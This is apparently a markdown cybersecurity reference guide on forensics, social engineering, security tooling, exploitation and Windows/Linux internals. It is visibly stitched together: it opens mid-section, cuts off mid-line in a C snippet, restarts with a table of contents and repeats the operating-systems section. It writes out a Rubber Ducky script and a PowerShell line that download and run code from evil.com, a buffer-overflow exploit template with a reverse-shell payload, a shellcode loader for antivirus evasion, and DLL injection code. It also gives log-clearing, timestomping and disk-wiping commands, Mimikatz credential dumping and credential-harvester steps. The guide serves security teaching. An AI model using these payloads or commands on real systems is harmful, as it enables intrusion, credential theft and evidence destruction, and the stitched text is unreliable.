C:\Windows\System32\Config\SYSTEM   - System configuration
C:\Windows\System32\Config\SOFTWARE - Installed software
NTUSER.DAT                          - User registry hive

# Event Logs
C:\Windows\System32\winevt\Logs\*.evtx

# Prefetch Files
C:\Windows\Prefetch\*.pf

# Browser Artifacts
%APPDATA%\Mozilla\Firefox\Profiles\
%LOCALAPPDATA%\Google\Chrome\User Data\

# Temp Files
%TEMP%
C:\Windows\Temp

# Volume Shadow Copies
vssadmin list shadows
```

##### Linux Artifacts
```
# Log Files
/var/log/auth.log       - Authentication
/var/log/syslog        - System events
/var/log/apache2/      - Web server
/var/log/messages      - General messages

# User Activity
~/.bash_history        - Command history
~/.ssh/               - SSH keys
~/.gnupg/             - GPG keys
~/.local/share/       - Application data

# System Files
/etc/passwd           - User accounts
/etc/shadow          - Password hashes
/etc/sudoers         - Sudo configuration
/etc/crontab         - Scheduled tasks
```

#### Forensic Tools

##### Autopsy/Sleuth Kit
```bash
# Create case
autopsy

# Command line tools
fls image.dd           # List files
icat image.dd 1234     # Extract file by inode
blkls image.dd         # List unallocated blocks
strings image.dd       # Extract strings
```

##### Additional Tools
- **EnCase**: Commercial forensic suite
- **X-Ways Forensics**: Advanced hex editor
- **SIFT Workstation**: SANS forensic toolkit
- **Paladin**: Live forensic USB
- **CAINE**: Computer Aided INvestigative Environment

### Network Forensics

#### Packet Capture
```bash
# tcpdump
tcpdump -i eth0 -w capture.pcap
tcpdump -r capture.pcap -n
tcpdump -r capture.pcap 'host 192.168.1.100'

# tshark (Wireshark CLI)
tshark -i eth0 -w capture.pcap
tshark -r capture.pcap -Y "http.request"
tshark -r capture.pcap -T fields -e ip.src -e ip.dst

# Wireshark filters
ip.addr == 192.168.1.100
tcp.port == 80
http.request.method == "POST"
frame contains "password"
```

#### Network Analysis Tools
- **NetworkMiner**: Automated packet analysis
- **Xplico**: Network forensic analysis
- **netwitness**: Network security monitoring
- **Zeek (formerly Bro)**: Network analysis framework

### Anti-Forensics Techniques

#### Data Hiding
- **Alternate Data Streams (ADS)**:
  ```batch
  echo secret > file.txt:hidden
  dir /R  # View ADS
  ```
- **Slack Space**: Unused file allocation space
- **Steganography**: Hidden data in images/audio
- **Encrypted Containers**: TrueCrypt/VeraCrypt

#### Timestamp Manipulation
```bash
# Windows - Timestomping
(Get-Item file.txt).CreationTime = '01/01/2020 12:00:00'
(Get-Item file.txt).LastWriteTime = '01/01/2020 12:00:00'
(Get-Item file.txt).LastAccessTime = '01/01/2020 12:00:00'

# Linux
touch -t 202001011200 file.txt
touch -r reference_file target_file  # Copy timestamps
```

#### Log Manipulation
```bash
# Windows
wevtutil cl System
wevtutil cl Security
wevtutil cl Application

# Clear specific events
wevtutil qe Security /q:"*[System[(EventID=4624)]]" /f:text | findstr /v "PATTERN" > temp.txt

# Linux
echo > /var/log/auth.log
history -c
kill -9 $  # Kill shell without saving history
```

#### Data Wiping
```bash
# Secure deletion
shred -vfz -n 7 file.txt      # Linux
sdelete -z C:                  # Windows (SysInternals)
cipher /w:C:\folder            # Windows built-in

# Full disk wipe
dd if=/dev/zero of=/dev/sda bs=4M
dd if=/dev/urandom of=/dev/sda bs=4M
```

### Incident Response Process

#### SANS Incident Response Methodology
1. **Preparation**
   - Incident response plan
   - Tools and resources
   - Team training
   - Communication procedures

2. **Identification**
   - Detect anomalies
   - Determine incident scope
   - Document initial findings
   - Alert stakeholders

3. **Containment**
   - Short-term: Isolate affected systems
   - Long-term: Temporary fixes
   - Evidence preservation
   - Network segmentation

4. **Eradication**
   - Remove malware
   - Patch vulnerabilities
   - Harden systems
   - Update security controls

5. **Recovery**
   - Restore systems
   - Monitor for reinfection
   - Verify functionality
   - Return to operations

6. **Lessons Learned**
   - Post-incident review
   - Update procedures
   - Improve defenses
   - Document findings

#### Incident Response Tools
```bash
# Live Response Collection
# Windows
wmic process list brief
netstat -anob
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Run
tasklist /svc

# Linux
ps auxww
netstat -tulpn
ls -la /etc/cron*
lsof -i

# Evidence Collection Script
#!/bin/bash
mkdir evidence_$(date +%Y%m%d_%H%M%S)
cd evidence_*
date > collection_time.txt
ps aux > processes.txt
netstat -an > network.txt
cp /var/log/* logs/
tar czf evidence.tar.gz *
```

---

## Social Engineering & Physical Security

### Social Engineering Fundamentals

#### Psychological Principles
- **Authority**: People obey authority figures
- **Urgency**: Time pressure causes poor decisions
- **Scarcity**: Limited availability motivates action
- **Social Proof**: Follow crowd behavior
- **Reciprocity**: Return favors received
- **Commitment**: Stay consistent with commitments
- **Liking**: Comply with people we like

#### Attack Types

##### Pretexting
- Create fabricated scenario
- Build trust through backstory
- Example: "IT support needs your password"

##### Phishing Variants
- **Phishing**: Mass email campaigns
- **Spear Phishing**: Targeted individuals
- **Whaling**: C-level executives
- **Vishing**: Voice/phone phishing
- **Smishing**: SMS phishing
- **Pharming**: DNS redirection

##### Physical Attacks
- **Tailgating/Piggybacking**: Follow authorized person
- **Shoulder Surfing**: Watch typing passwords
- **Dumpster Diving**: Trash information gathering
- **Badge Cloning**: Copy RFID access cards
- **USB Drops**: Malicious USB devices

#### Social Engineering Toolkit (SET)
```bash
# Start SET
setoolkit

# Menu options:
1) Social-Engineering Attacks
  1) Spear-Phishing Attack Vectors
  2) Website Attack Vectors
  3) Infectious Media Generator
  4) Create a Payload and Listener
  
# Example: Credential Harvester
1 → 2 → 3 → 2 (Site Cloner)
Enter URL to clone
Enter IP for POST back
```

### Physical Security

#### Access Control Systems

##### Lock Picking
- **Pin Tumbler Locks**: Pins must align at shear line
- **Bump Keys**: Specially cut keys for bumping
- **Lock Picking Tools**: Tension wrench + picks
- **Tubular Locks**: Circular pin arrangement
- **Electronic Locks**: Vulnerable to replay attacks

##### RFID/Badge Systems
```bash
# Proxmark3 - RFID tool
proxmark3> lf search       # Low frequency card search
proxmark3> hf search       # High frequency card search
proxmark3> lf em4x clone   # Clone EM4x card

# Badge cloning process:
1. Read legitimate badge
2. Extract card ID/facility code
3. Write to blank card
4. Test access
```

##### Bypassing Physical Security
- **Door Bypass**: Under-door tools, latch slipping
- **Motion Sensors**: Move slowly, IR flooding
- **Glass Break Sensors**: Frequency masking
- **Cameras**: IR LEDs, blind spots, looping

#### USB Attack Devices

##### USB Rubber Ducky
```bash
# Ducky Script Example
DELAY 1000
GUI r
DELAY 200
STRING powershell
ENTER
DELAY 500
STRING IEX(New-Object Net.WebClient).downloadString('http://evil.com/payload.ps1')
ENTER
```

##### Bash Bunny
- **Switch positions**: Different attack modes
- **Payloads**: QuickCreds, Responder, nmapper
- **LED status**: Attack stages indication

##### BadUSB
- **Reprogram firmware**: Change device type
- **Keystroke injection**: Act as keyboard
- **Network adapter**: MITM attacks
- **Mass storage**: Exfiltration

##### USB Kill
- **Charges capacitors from USB power**
- **Discharges -200V back to data lines**
- **Destroys unprotected hardware**
- **Defense**: USB port protection/disabling

### Advanced Social Engineering

#### Vishing Techniques
- **Caller ID Spoofing**: Fake legitimate numbers
- **IVR Systems**: Navigate phone menus
- **Voicemail Hacking**: Default PINs
- **Conference Bridge**: Join unauthorized

#### Business Email Compromise (BEC)
1. **Research**: Study target organization
2. **Compromise**: Gain email access
3. **Monitor**: Learn patterns and contacts
4. **Execute**: Wire transfer requests
5. **Cash Out**: Move money quickly

#### Watering Hole Attacks
1. Identify sites targets visit
2. Compromise legitimate site
3. Inject exploit code
4. Wait for victims
5. Deploy payload

### OSINT for Social Engineering

#### Information Gathering
```bash
# Social Media
theHarvester -d target.com -b linkedin
sherlock username  # Check username across sites

# Email Discovery
hunter.io
phonebook.cz
clearbit.com

# Data Breaches
haveibeenpwned.com
dehashed.com
leakcheck.net

# People Search
pipl.com
spokeo.com
truepeoplesearch.com
```

#### Creating Believable Personas
- Use AI-generated faces (thispersondoesnotexist.com)
- Build social media history
- Create email with target's naming convention
- Join relevant groups/forums
- Establish credibility over time

---

## Security Tools & Automation

### Essential Tool Categories

#### Reconnaissance Tools
- **Passive**: OSINT Framework, Recon-ng, theHarvester
- **Active**: Nmap, Masscan, ZMap
- **Web**: Dirb, Gobuster, ffuf
- **DNS**: dnsrecon, dnsenum, fierce

#### Vulnerability Scanners
- **Network**: Nessus, OpenVAS, Nexpose
- **Web**: Burp Suite, OWASP ZAP, Nikto
- **Code**: SonarQube, Checkmarx, Fortify

#### Exploitation Frameworks
- **General**: Metasploit, Core Impact
- **Web**: BeEF, SQLmap
- **Wireless**: Aircrack-ng suite
- **Password**: Hashcat, John the Ripper

### Automation & Scripting

#### Bash Scripting for Security
```bash
#!/bin/bash
# Automated recon script

TARGET=$1
OUTPUT_DIR="recon_$TARGET_$(date +%Y%m%d)"
mkdir -p $OUTPUT_DIR

echo "[*] Starting recon on $TARGET"

# DNS enumeration
echo "[*] DNS Enumeration"
dnsrecon -d $TARGET -t std -j $OUTPUT_DIR/dns.json

# Subdomain enumeration
echo "[*] Subdomain Enumeration"
sublist3r -d $TARGET -o $OUTPUT_DIR/subdomains.txt

# Port scanning
echo "[*] Port Scanning"
nmap -sS -sV -O -p- $TARGET -oA $OUTPUT_DIR/nmap

# Web scanning
echo "[*] Web Application Scanning"
nikto -h https://$TARGET -o $OUTPUT_DIR/nikto.txt

echo "[*] Recon complete. Results in $OUTPUT_DIR"
```

#### Python Security Scripts
```python
#!/usr/bin/env python3
import socket
import sys
import threading

def port_scanner(host, port):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(1)
        result = sock.connect_ex((host, port))
        if result == 0:
            print(f"[+] Port {port}: Open")
        sock.close()
    except:
        pass

def main():
    if len(sys.argv) != 2:
        print("Usage: python3 scanner.py <target>")
        sys.exit(1)
    
    target = sys.argv[1]
    print(f"[*] Scanning {target}")
    
    threads = []
    for port in range(1, 1025):
        t = threading.Thread(target=port_scanner, args=(target, port))
        threads.append(t)
        t.start()
    
    for t in threads:
        t.join()

if __name__ == "__main__":
    main()
```

#### PowerShell for Security
```powershell
# Network discovery
1..254 | ForEach-Object {
    $ip = "192.168.1.$_"
    if (Test-Connection -ComputerName $ip -Count 1 -Quiet) {
        Write-Host "$ip is alive" -ForegroundColor Green
        
        # Port scan common ports
        @(21,22,23,25,80,443,445,3389) | ForEach-Object {
            $port = $_
            $tcp = New-Object Net.Sockets.TcpClient
            try {
                $tcp.Connect($ip, $port)
                Write-Host "  Port $port is open" -ForegroundColor Yellow
                $tcp.Close()
            } catch {}
        }
    }
}
```

### Tool Configuration

#### Nmap Customization
```bash
# Custom NSE script location
~/.nmap/scripts/

# Timing templates
-T0  # Paranoid (5 min timeout)
-T1  # Sneaky (15 sec timeout)
-T2  # Polite (0.4 sec timeout)
-T3  # Normal (default)
-T4  # Aggressive (0.01 sec timeout)
-T5  # Insane (0.005 sec timeout)

# Custom User-Agent
--script-args http.useragent="Custom UA"

# Spoofing and Decoy
-D RND:10                  # 10 random decoys
-S 192.168.1.200          # Spoof source
--spoof-mac Dell          # Spoof MAC vendor
```

#### Metasploit Customization
```ruby
# ~/.msf4/msfconsole.rc
setg RHOSTS 192.168.1.0/24
setg LHOST eth0
setg VERBOSE true
use auxiliary/scanner/portscan/tcp
```

#### Burp Suite Configuration
- **Proxy**: Configure browser, SSL certs
- **Intruder**: Payload positions and lists
- **Scanner**: Active/passive scanning options
- **Extensions**: SQLiPy, AuthMatrix, Logger++

### Security Distributions

#### Kali Linux
- **History**: BackTrack → Kali (Debian-based)
- **Tools**: 600+ pre-installed security tools
- **Versions**: Light, Full, Custom builds
- **Architecture**: i386, amd64, armel, armhf

##### Kali Setup
```bash
# Update Kali
apt update && apt upgrade -y && apt dist-upgrade -y

# Install missing tools
apt install package-name

# Enable SSH
systemctl enable ssh
systemctl start ssh

# Create custom build
git clone https://gitlab.com/kalilinux/build-scripts/live-build-config
cd live-build-config
./build.sh --variant light --verbose
```

#### Other Security Distributions
- **Parrot OS**: Privacy-focused, lighter than Kali
- **BlackArch**: Arch-based, 2000+ tools
- **Pentoo**: Gentoo-based, highly customizable
- **SANS SIFT**: Forensics focused
- **REMnux**: Malware analysis

### Lab Environments

#### Virtual Lab Setup
```bash
# VirtualBox networking
- NAT: Internet access, isolated
- Bridged: Direct network access
- Host-only: Host and VMs only
- Internal: VMs only

# Vulnerable VMs
- Metasploitable 2/3
- DVWA (Damn Vulnerable Web App)
- WebGoat
- VulnHub machines
- HackTheBox (online)
- TryHackMe (online)
```

#### Building a Security Lab
1. **Hypervisor**: VMware/VirtualBox/Proxmox
2. **Attack Machine**: Kali/Parrot
3. **Vulnerable Targets**: Multiple OSes
4. **Network Simulation**: GNS3/EVE-NG
5. **Traffic Analysis**: Security Onion
6. **Documentation**: Wiki/notes system

---

## Advanced Exploitation Techniques

### Buffer Overflow Exploitation

#### Memory Architecture
```
High Memory Addresses
[Kernel Space]
[Stack] ← Grows downward
[Shared Libraries]
[Heap] ← Grows upward
[BSS - Uninitialized Data]
[Data - Initialized Data]
[Text - Program Code]
Low Memory Addresses
```

#### Stack Frame Layout
```
[Previous Stack Frame]
[Return Address]      ← Target for overwrite
[Saved Frame Pointer]
[Local Variables]     ← Buffer location
[Function Arguments]
```

#### Exploitation Process
```python
#!/usr/bin/env python
# Buffer overflow exploit template

import struct
import socket

# Configuration
target_ip = "192.168.1.100"
target_port = 9999

# Exploitation components
offset = 146                      # Offset to EIP
jmp_esp = struct.pack("<I", 0x625011AF)  # JMP ESP address
nop_sled = "\x90" * 16           # NOP sled

# msfvenom -p windows/shell_reverse_tcp LHOST=192.168.1.200 LPORT=4444 -b "\x00" -f python
shellcode = (
    "\xda\xc1\xba\x4f\x28\xb3\x60\xd9\x74\x24\xf4\x5e\x31\xc9\xb1"
    # ... truncated for brevity
)

# Build exploit
payload = "A" * offset
payload += jmp_esp
payload += nop_sled
payload += shellcode

# Send exploit
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect((target_ip, target_port))
s.send(payload)
s.close()
```

#### Protection Bypasses

##### DEP Bypass (Return-Oriented Programming)
```python
# ROP chain example
rop_chain = ""
rop_chain += struct.pack("<I", 0x77c1e844)  # POP EBP # RETN
rop_chain += struct.pack("<I", 0x41414141)  # Junk
rop_chain += struct.pack("<I", 0x77c1e844)  # POP EAX # RETN
rop_chain += struct.pack("<I", 0x90909090)  # NOP
```

##### ASLR Bypass
- **Information Leak**: Leak memory address first
- **Partial Overwrite**: Overwrite least significant bytes
- **Brute Force**: Repeatedly try (32-bit feasible)
- **Non-ASLR Modules**: Use addresses from non-ASLR DLLs

#### Structured Exception Handler (SEH) Exploitation
```
[Buffer][SEH][nSEH][Shellcode]
         ↑     ↑
         |     └── Overwrite with JMP instructions
         └── Overwrite with POP POP RET address
```

### Advanced Process Injection

#### DLL Injection Methods
```c
// Classic DLL Injection
HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, dwPID);
LPVOID pRemoteBuf = VirtualAllocEx(hProcess, NULL, strlen(DLL_PATH), 
                                   MEM_COMMIT, PAGE_READWRITE);
WriteProcessMemory(hProcess, pRemoteBuf, (LPVOID)DLL_PATH, strlen(DLL_PATH), NULL);
HANDLE hThread = CreateRemoteThread(hProcess, NULL, 0, LoadLibraryA, pRemoteBuf, 0, NULL);
```

#### Process Hollowing
1. Create suspended process
2. Unmap original executable
3. Allocate memory in target
4. Write malicious code
5. Set entry point
6. Resume process

#### Reflective DLL Injection
- DLL maps itself into memory
- No LoadLibrary call needed
- Harder to detect
- Used by Meterpreter

### Rootkit Techniques

#### Kernel Rootkits
- **DKOM**: Direct Kernel Object Manipulation
- **SSDT Hooking**: System Service Descriptor Table
- **IDT Hooking**: Interrupt Descriptor Table
- **IRP Hooking**: I/O Request Packet

#### User-Mode Rootkits
- **IAT Hooking**: Import Address Table
- **Inline Hooking**: Direct code modification
- **SetWindowsHookEx**: Windows message hooks

### Evasion Techniques

#### Anti-Virus Evasion
```python
# Encoding payload
import base64

shellcode = b"\x31\xc0\x50\x68\x2f\x2f\x73\x68..."
encoded = base64.b64encode(shellcode)

# Decoder stub
decoder = """
import base64
import ctypes

encoded = "%s"
shellcode = base64.b64decode(encoded)
ctypes.windll.kernel32.VirtualAlloc.restype = ctypes.c_void_p
ptr = ctypes.windll.kernel32.VirtualAlloc(0, len(shellcode), 0x3000, 0x40)
ctypes.windll.kernel32.RtlMoveMemory(ptr, shellcode, len(shellcode))
ht = ctypes.windll.kernel32.CreateThread(0, 0, ptr, 0, 0, 0)
ctypes.windll.kernel32.WaitForSingleObject(ht, -1)
""" % encoded.decode()
```

#### Sandbox Detection
```c
// Check for common sandbox artifacts
// Low RAM
MEMORYSTATUSEX memStatus;
memStatus.dwLength = sizeof(memStatus# Complete Cybersecurity Reference Guide - Comprehensive

## Table of Contents
1. [Pop Culture & Historical Context](#pop-culture--historical-context)
2. [Foundational Security Concepts](#foundational-security-concepts)
3. [Operating Systems Deep Dive](#operating-systems-deep-dive)
4. [Networking & Infrastructure](#networking--infrastructure)
5. [Web Application Security](#web-application-security)
6. [Penetration Testing & Red Team Operations](#penetration-testing--red-team-operations)
7. [Cryptography & Authentication](#cryptography--authentication)
8. [Digital Forensics & Incident Response](#digital-forensics--incident-response)
9. [Social Engineering & Physical Security](#social-engineering--physical-security)
10. [Security Tools & Automation](#security-tools--automation)
11. [Advanced Exploitation Techniques](#advanced-exploitation-techniques)
12. [Cloud & Modern Infrastructure](#cloud--modern-infrastructure)
13. [Compliance & Governance](#compliance--governance)
14. [Emerging Technologies & Future Threats](#emerging-technologies--future-threats)
15. [Career Development & Learning](#career-development--learning)

---

## Pop Culture & Historical Context

### Classic Cybersecurity Films
- **Johnny Mnemonic (1995)**: Data courier with brain storage - shows early vision of data smuggling and information overload
- **GoldenEye (1995)**: Satellite weapon hacking - demonstrates how infrastructure becomes weaponized, EMP (Electromagnetic Pulse) attacks
- **Disclosure (1994)**: Corporate espionage through email systems and database manipulation - shows insider threats
- **Jurassic Park (1993)**: "It's a Unix system!" - Actually IRIX (SGI's Unix) FSN (File System Navigator) 3D file browser. Nedry's "white rabbit object" backdoor shows insider sabotage
- **The Lawnmower Man (1992)**: Virtual reality and AI (Artificial Intelligence) consciousness - explores digital transcendence risks
- **Die Hard (1988)**: Building security systems and social engineering - fake security guard, physical security bypass
- **Three Days of the Condor (1975)**: Intelligence operations, "Trust nobody" principle - reading patterns reveal secrets
- **Tron (1982)**: Early visualization of digital worlds - programs as entities, the MCP (Master Control Program) as malicious AI
- **Pirates of Silicon Valley (1999)**: Tech industry origins - shows how Jobs and Gates started, ethical flexibility in business

### Essential Security Cinema
- **Sneakers (1992)**: Social engineering masterpiece - "too many secrets" anagram, "My voice is my passport"
- **WarGames (1983)**: War dialing (automated phone scanning), WOPR (War Operation Plan Response) nuclear control, "Shall we play a game?"
- **The Matrix (1999)**: Reality of security systems - red pill/blue pill choice, "there is no spoon" (question assumptions)
- **Hackers (1995)**: "Hack the planet!" - Depicts hacker culture, though technically inaccurate. Shows dumpster diving, social engineering
- **The Net (1995)**: Identity theft pre-social media - shows dangers of digital dependency, backdoors in software

### Modern Security Media
- **Mr. Robot**: Realistic hacking techniques - uses actual tools (Kali Linux, Metasploit), shows mental health aspects, fsociety (play on Anonymous)
- **Black Mirror episodes**: Each explores different tech dystopia - "Shut Up and Dance" (webcam RAT - Remote Access Trojan), "Hated in the Nation" (IoT weaponization)
- **Silicon Valley**: Tech industry security culture - "middle-out compression" (fictional but highlights tech hype), shows startup dynamics

### Historical Attacks & Actors
- **NotPetya (2017)**: Disguised as ransomware, actually a wiper. Spread via MeDoc (Ukrainian tax software) supply chain attack. Cost $10+ billion globally
- **Shadow Brokers (2016-2017)**: Leaked NSA (National Security Agency) tools including:
  - EternalBlue: SMB (Server Message Block) exploit later used in WannaCry
  - EternalRomance: Another SMB exploit
  - DoublePulsar: Backdoor implant
- **Stuxnet (2010)**: First known cyberweapon targeting physical infrastructure (Iranian nuclear centrifuges)
- **Operation Aurora (2009)**: Chinese APT (Advanced Persistent Threat) targeting Google and others
- **Lumma Stealer**: Information stealing malware with 394,000+ infections - steals passwords, cookies, crypto wallets

### Intelligence Agencies & Groups
- **Five Eyes Alliance**: Intelligence sharing between US, UK, Canada, Australia, New Zealand
- **GRU (Main Intelligence Directorate)**: Russian military intelligence
  - Unit 26165: APT28/Fancy Bear
  - Unit 74455: Sandworm
  - DUNE: Codename for GRU cyber operations
- **APT Groups Naming**: Security companies assign names:
  - FireEye: APT1, APT28, etc.
  - CrowdStrike: Animal names (Bears=Russia, Pandas=China)
  - Not self-designated names

### Notable Figures & Cases
- **Chelsea Manning**: Leaked 750,000+ classified documents to WikiLeaks - shows insider threat impact
- **Edward Snowden**: NSA contractor who revealed mass surveillance programs (PRISM, XKeyscore)
- **Kevin Mitnick**: Famous social engineer - "Ghost in the wires"
- **How Hacking Groups Get Names**: Researchers assign based on tactics, targets, or artifacts found in malware

---

## Foundational Security Concepts

### Core Security Principles

#### CIA Triad (Confidentiality, Integrity, Availability)
- **Confidentiality**: Information accessible only to authorized parties - encryption, access controls
- **Integrity**: Data accuracy maintained - hashing, digital signatures
- **Availability**: Systems accessible when needed - redundancy, DDoS (Distributed Denial of Service) protection

#### AAA Framework (Authentication, Authorization, Accounting)
- **Authentication**: Verify identity - "Who are you?" (passwords, biometrics)
- **Authorization**: Verify permissions - "What can you do?" (ACLs - Access Control Lists)
- **Accounting**: Track actions - "What did you do?" (audit logs)

#### Defense Strategies
- **Defense in Depth**: Multiple security layers like castle defenses (walls, moat, guards)
- **Zero Trust Architecture**: "Never trust, always verify" - assume breach has occurred
- **Least Privilege**: Minimum access needed - janitor doesn't need CEO (Chief Executive Officer) keys
- **Separation of Duties**: Split critical tasks - nuclear launch requires two keys
- **Rules of Engagement (RoE)**: Legal/ethical boundaries - always get written permission before testing

### Risk & Compliance Concepts

#### Risk Calculation
```
Risk = Probability × Impact
Example: 10% chance × $1,000,000 loss = $100,000 risk value
```

#### Important Time Metrics
- **TTD (Time To Detect)**: How long to discover breach (industry average: 200+ days)
- **TTM (Time To Mitigate)**: How long to fix after detection
- **MTTD (Mean Time To Detection)**: Average detection time across incidents
- **MTTR (Mean Time To Response/Repair)**: Average fix time
- **MTBF (Mean Time Between Failures)**: Reliability metric
- **RTO (Recovery Time Objective)**: Maximum acceptable downtime
- **RPO (Recovery Point Objective)**: Maximum acceptable data loss

#### ACID Properties (Database Integrity)
- **Atomicity**: All-or-nothing transactions (debit AND credit, not just one)
- **Consistency**: Database rules maintained (foreign keys valid)
- **Isolation**: Concurrent transactions don't interfere
- **Durability**: Committed data survives crashes

### Attack Surface & Vectors

#### SPOF (Single Point of Failure)
Components whose failure brings down everything:
- Single ISP (Internet Service Provider) connection
- One domain controller
- Lone database server
- Single network path

#### Target Classification for Penetration Testing
- **Primary targets**: Direct objective achievement (Domain Controller for AD - Active Directory compromise)
- **Secondary targets**: Information gathering (HR systems for employee names/titles)
- **Tertiary targets**: Easy wins for distraction (outdated web server to make noise while real attack happens elsewhere)

#### Understanding Egress vs Ingress
- **Ingress**: Incoming traffic (outside → inside) - usually heavily filtered
- **Egress**: Outgoing traffic (inside → outside) - often overlooked, allows data exfiltration
- Why it matters: "Attackers need ingress for access but egress for profit"

---

## Operating Systems Deep Dive

### Windows Systems Architecture

#### Core Windows Concepts
- **ROOT/Administrator**: Highest Windows privilege (unlike Linux where root is UID 0)
- **SYSTEM Account**: Higher than Administrator - services run as this
- **Registry**: Hierarchical configuration database
  - **HKLM (HKEY_LOCAL_MACHINE)**: System-wide settings
  - **HKCU (HKEY_CURRENT_USER)**: User-specific settings
  - **HKCR (HKEY_CLASSES_ROOT)**: File associations
- **Event Viewer**: Centralized logging
  - Security log: Authentication events (Event ID 4624 = successful logon)
  - System log: Driver/service issues
  - Application log: Program events
- **UAC (User Account Control)**: Elevation prompt - can be bypassed via various methods
- **Group Policy (GPO - Group Policy Object)**: Centralized configuration - "How enterprises shoot themselves in the foot at scale"

#### Critical Windows Paths (Full Explanations)
```
C:\Windows\System32\Config\SAM     # Security Account Manager - contains password hashes
C:\Windows\System32\Config\SYSTEM  # Contains SysKey to decrypt SAM
C:\Windows\System32\Config\SOFTWARE # Installed software registry hive
C:\Windows\System32\Config\SECURITY # Security policies
C:\Windows\repair\SAM              # Backup SAM often forgotten, unencrypted
%SYSTEMROOT%\repair\               # Old repair files may have plaintext passwords
%TEMP% (C:\Users\[user]\AppData\Local\Temp) # Temporary files, often contains sensitive data
%APPDATA% (C:\Users\[user]\AppData\Roaming) # Application data
UserProfile\AppData\Local\Microsoft\Windows\Temporary Internet Files\ # Browser cache
```

#### Windows Authentication Deep Dive
- **NTLM (NT LAN Manager) Hash**: 
  - NTLMv1: Weak, deprecated but still found
  - NTLMv2: Better but vulnerable to relay attacks
  - Format: `Username:Domain:LMHash:NTHash`
- **LSASS.exe (Local Security Authority Subsystem Service)**: 
  - Process storing credentials in memory
  - Target for Mimikatz dumps
  - Protected Process Light (PPL) in newer Windows
- **SAM Database**: Local user storage
  - Locked while Windows running
  - Volume Shadow Copy bypass
  - Offline access via Linux
- **Mimikatz**: The "Swiss Army knife" of Windows credentials
  - `sekurlsa::logonpasswords` - Dump plaintext passwords
  - `lsadump::sam` - Dump SAM hashes
  - Works because Windows keeps passwords in memory for SSO (Single Sign-On)

---

## Operating Systems Deep Dive

### Windows Systems Architecture

#### Core Windows Concepts
- **ROOT**: In Windows context, highest privilege level (SYSTEM/Administrator)
- **Registry**: Hierarchical database storing settings (HKLM, HKCU, etc.)
- **Event Viewer**: Centralized logging (Security, System, Application logs)
- **UAC (User Account Control)**: Elevation prompt for admin tasks
- **Group Policy**: Centralized configuration management
- **Windows Firewall**: Host-based network filtering

#### Critical Windows Paths
```
C:\Windows\System32\Config\SAM     - Security Account Manager (password hashes)
C:\Windows\System32\Config\SYSTEM  - System registry hive
C:\Windows\repair\SAM              - Backup SAM for offline attacks
%SYSTEMROOT%\repair\               - Repair folder with backups
%TEMP%, %APPDATA%                  - User temporary files
UserProfile\AppData\Local\Microsoft\Windows\Temporary Internet Files\
```

#### Windows Authentication
- **NTLM Hash**: Windows password storage format
- **NT/LM Hashes**: Legacy (LM) and modern (NT) formats
- **LSASS.exe**: Process storing credentials in memory
- **SAM Database**: Local user account storage
- **SYSTEM File**: Contains SysKey to decrypt SAM
- **Mimikatz**: Tool for credential extraction from memory

#### Windows Commands Deep Dive
```batch
# System Information
systeminfo                         # Full system details
wmic qfe get                      # Installed hotfixes/patches
wmic os get name,servicepackmajorversion

# User Enumeration  
whoami /groups                     # Current user's groups
net user /domain                   # Domain users
net localgroup administrators      # Local admin members
net accounts                       # Password policy

# Network Discovery
net view                          # Network computers
net view /domain                  # Domain computers
net share                         # Shared resources
netstat -bnao                     # Network connections with PIDs

# Process Management
tasklist /FI "username eq system" /v    # SYSTEM processes
wmic process get caption,executablepath,commandline
wmic process where name="process.exe" call terminate

# WMI Examples
wmic nicconfig get ipaddress,macaddress
wmic computersystem get username
wmic netlogin get name,lastlogon
wmic desktop get screensaversecure,screensavertimeout
```

#### Windows PowerShell & PowerShell ISE (Integrated Scripting Environment)
```powershell
# Version and patches
$PSVersionTable  # Shows PowerShell version - important for attack compatibility
Get-Host | Select Version
Get-HotFix  # KB (Knowledge Base) patches installed - find missing patches

# ISE - GUI for PowerShell development
# Why attackers love PowerShell: Installed by default, powerful, trusted by AV

# Common attack patterns
IEX (IWR 'http://evil.com/script.ps1')  # Download & execute in memory
[System.Convert]::FromBase64String()     # Decode base64 payloads
-EncodedCommand  # Pass base64 encoded commands
-ExecutionPolicy Bypass  # Bypass script restrictions
-WindowStyle Hidden  # Hide window from user
```

### Linux Systems Architecture

#### Linux Kernel vs Distribution (Analogy for Beginners)
- **Kernel**: The engine of a car - does the actual work
  - Linux kernel versions: 5.x, 6.x (major.minor.patch)
  - Controls hardware, memory, processes
  - Same kernel can power different distros
- **Distribution**: The complete car with interior, body, features
  - Ubuntu, Debian, RedHat, Arch - all use Linux kernel
  - Each adds package managers, default software, configurations
  - Like car manufacturers using same engine differently

#### Understanding ROOT in Linux
- **root user**: UID (User ID) 0 - god mode on system
- **# prompt vs $ prompt**: # means root, $ means regular user
- **sudo**: "Super User DO" - temporary root privileges
- **Why dangerous**: No safety checks, can delete everything with one command

#### File System Hierarchy Standard (FHS) - Why Organized This Way
```
/                   # Root - Everything starts here (unlike Windows C:\)
├── /bin           # Binaries - Essential commands (ls, cat, etc.)
├── /boot          # Boot files - Kernel lives here
├── /dev           # Devices - Everything is a file in Linux, even hardware
│   ├── /dev/null  # Black hole - discards everything sent to it
│   ├── /dev/zero  # Infinite zeros - used for wiping
│   └── /dev/random # Random data generator
├── /etc           # "Editable Text Configuration" - System configs
│   ├── /etc/passwd    # User list (world-readable) - not passwords!
│   ├── /etc/shadow    # Actual password hashes (root only)
│   ├── /etc/sudoers   # Who can sudo - edit with visudo only
│   └── /etc/hosts     # Static IP mappings - old school DNS
├── /home          # User homes - like C:\Users in Windows
├── /mnt           # Mount point - temporary drive mounting
├── /opt           # Optional software - third-party apps
├── /proc          # Process info - virtual filesystem, not real files
├── /root          # Root's home - not same as / root
├── /tmp           # Temporary - often cleared on reboot, world-writable
├── /usr           # User System Resources (not "user")
├── /var           # Variable data - logs, mail, websites
└── /dev/shm       # Shared memory - RAM disk, leaves no disk traces
```

#### Important Linux Concepts

##### Everything is a File Philosophy
- Devices: `/dev/sda` (hard drive)
- Processes: `/proc/1234/` (process info)
- Even network connections appear as files
- Why powerful: Same commands work on everything

##### Dotfiles (Hidden Files)
- **. prefix**: Makes files hidden (`.bashrc`, `.ssh/`)
- **Why**: Reduces clutter, protects configs
- `ls -a`: Shows all including hidden
- Security: Attackers hide tools as dotfiles

##### File Descriptors
